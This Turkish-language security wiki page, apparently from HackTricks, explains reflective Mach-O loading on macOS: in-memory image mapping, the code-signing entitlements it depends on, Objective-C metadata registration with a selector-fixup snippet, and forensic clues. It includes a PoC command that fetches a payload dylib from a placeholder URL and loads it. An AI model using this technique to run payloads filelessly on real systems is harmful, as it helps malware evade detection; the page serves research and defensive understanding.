# <span class="translation-source-anchor" id="reflective-mach-o-loading-on-macos"></span>macOS'te yansıtmalı Mach-O yükleme

{{#include ../../../banners/hacktricks-training.md}}

Yansıtmalı bir yükleyici, Mach-O imajını kendi sürecinde zaten bulunan baytlardan eşler, ardından bir yük dosyasını açması için sistem yükleyicisine başvurmadan imajı bağlar ve başlatıcılarını çalıştırır. Bu, **süreç içi kod yürütmedir**; ayrıcalık yükseltme veya uzak sürece kod enjekte etme yöntemi değildir.<sup>[[2]](#references)</sup>

Son macOS sürümlerinde eski `NSCreateObjectFileImageFromMemory`/`NSLinkModule` yolu imajı diske yazar. ReflectiveLoader bunun yerine eski Apple dyld yükleme kodunu içerir; Wardle bunu macOS 15 ve 26'da gösterdi.<sup>[[2]](#references)[[3]](#references)</sup>

Yükleyici Hardened Runtime kullanıyorsa, imza taşımayan bellek içi kodu için `com.apple.security.cs.allow-unsigned-executable-memory` veya `com.apple.security.cs.disable-executable-page-protection` gibi bir yürütülebilir bellek istisnası gerekir; aksi takdirde kod imzası denetimi yürütmeyi engeller. Bu, yükleyiciyle ilgili bir imzalama kısıtlamasıdır; ayrıcalık yükseltme yöntemi değildir. [macOS yetkilendirme anahtarları başvurusuna](../macos-security-protections/macos-dangerous-entitlements.md#comapplesecuritycsallow-unsigned-executable-memory) bakın.<sup>[[2]](#references)</sup>

PoC için ham Mach-O **bundle, framework veya dylib** sunan bir URL belirtin. `main.mm` dosyası boş indirmeleri reddeder ve `LC_DYLD_CHAINED_FIXUPS` kullanan yüklerin desteklenmediğini belirtir. Yerel bir yol adı da kabul edilir, ancak bu girdi dosyasız bir iş akışı değildir. URL biçimi baytları `NSData` içine okur ve arabelleğini ve uzunluğunu `custom_dlopen_from_memory`'e aktarır.<sup>[[4]](#references)</sup>

```bash
./PoC 'https://example.invalid/payload.dylib'
```

İçerilen yükleyici `ImageLoaderMachO::instantiateFromMemory`'yi çağırır, ardından `image->link`. Objective-C meta verilerini, kurucuları çalıştıran `image->runInitializers` öncesinde **bağlama işleminden sonra** kaydeder.<sup>[[5]](#references)</sup> Kayıt yapılmazsa, Objective-C mesajı gönderen bir kurucu `unrecognized selector sent to instance` hatasıyla başarısız olabilir.<sup>[[3]](#references)</sup> Bkz. [dyld'nin olağan imaj yükleme akışı](macos-library-injection/macos-dyld-process.md#flow) ve [Mach-O bölümleri başvurusu](../macos-files-folders-and-binaries/universal-binaries-and-mach-o-format.md#objective-c-common-sections).

## <span class="translation-source-anchor" id="activating-objective-c-metadata"></span>Objective-C meta verilerini etkinleştirme

Eski imaj yükleyicisini gömmek, normal dyld yüklemesinden farklı olarak, yükün Objective-C meta verilerini `libobjc` tarafından kullanılabilir hâle otomatik olarak getirmez.<sup>[[3]](#references)</sup> Uyarlanmış LLVM JIT yaklaşımı, eşlenmiş `__DATA` ve `__DATA_CONST` Objective-C bölümlerini tarar, ardından kurucular çalıştırılmadan önce şu adımları uygular:<sup>[[1]](#references)[[5]](#references)[[6]](#references)</sup>

1. `__objc_selrefs` içinde `sizeof(SEL)` adımlarıyla ilerleyin. Boş olmayan her seçicinin adını `sel_getName` ile alın, `sel_registerName`'e aktarın ve bölümdeki işaretçiyi kanonik `SEL` ile değiştirin.
2. `__objc_classlist` içindeki sınıfları toplayın ve önce üst sınıf bağımlılıklarını çözerek `objc_readClassPair` ile kaydedin.
3. `__objc_classrefs` ve `__objc_superrefs` içindeki başvuruları kayıtlı sınıflara veya metak sınıflara yönlendirecek şekilde yeniden yazın ve `__objc_catlist` içindeki kategori yöntemlerini ekleyin.

Örneğin, `ObjCRuntime.cpp` içindeki seçici düzeltme işlemi şu işleme denktir:<sup>[[6]](#references)</sup>

```objectivec
for (uint8_t *cursor = sectionStart;
     cursor < sectionStart + selRefsSectionSize;
     cursor += sizeof(SEL)) {
    SEL *selector = (SEL *)cursor;
    if (*selector == NULL) continue;
    *selector = sel_registerName(sel_getName(*selector));
}
```

PoC, Objective-C çalışma zamanının dahili davranışlarına dayanır ve tüm Mach-O biçimi özelliklerini desteklemez, bu nedenle kayıt kodu, genel amaçlı ve doğrudan kullanılabilir bir yükleyiciden ziyade uygulama örneği niteliğindedir.<sup>[[1]](#references)[[4]](#references)[[6]](#references)</sup> Kayıt, yük tarafından tanımlanan sınıfların yanı sıra başvurulan Apple sınıfları ve yöntemleri için de gereklidir ve payload tarafından tanımlanan sınıflar için de.<sup>[[3]](#references)</sup>

Yansıtmalı olarak yüklenen bir imge, yazarın testlerinde `dyld_all_image_infos` içinde görünmüyor. Bunun yerine, anonim yürütülebilir eşlemeleri `dylib` adı belirtilmemiş bölgeler olarak `vmmap` içinde görünebilir; örneklenen kareler `<unknown binary>` olarak gösterilebilir. Bunlar, bu yükleyiciye güvenilir biçimde atıfta bulunmaktan ziyade inceleme ipuçlarıdır ve başka bir sürecin görev bilgilerine erişim yetkilendirmeyle kısıtlanır. Süreç erişimi kısıtlamaları için [macOS bellek dökümü](../macos-files-folders-and-binaries/macos-memory-dumping.md) bölümüne bakın.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [macOS'te LLVM JIT, Objective-C ve Swift: bilgi dökümü](https://stanislaw.github.io/2018-09-03-llvm-jit-objc-and-swift-knowledge-dump.html)
- [2] [macOS'te Yansıtmalı Kod Yüklemeyi Geri Getirme (Bölüm I)](https://objective-see.org/blog/blog_0x7C.html)
- [3] [macOS'te Yansıtmalı Kod Yüklemeyi Geri Getirme (Bölüm II)](https://objective-see.org/blog/blog_0x82.html)
- [4] [ReflectiveLoader PoC main.mm](https://github.com/pwardle/ReflectiveLoader/blob/main/PoC/PoC/main.mm)
- [5] [ReflectiveLoader custom_dlfcn.cpp](https://github.com/pwardle/ReflectiveLoader/blob/main/loader/src/custom_dlfcn.cpp)
- [6] [ReflectiveLoader ObjCRuntime.cpp](https://github.com/pwardle/ReflectiveLoader/blob/main/loader/src/ObjCRuntime.cpp)
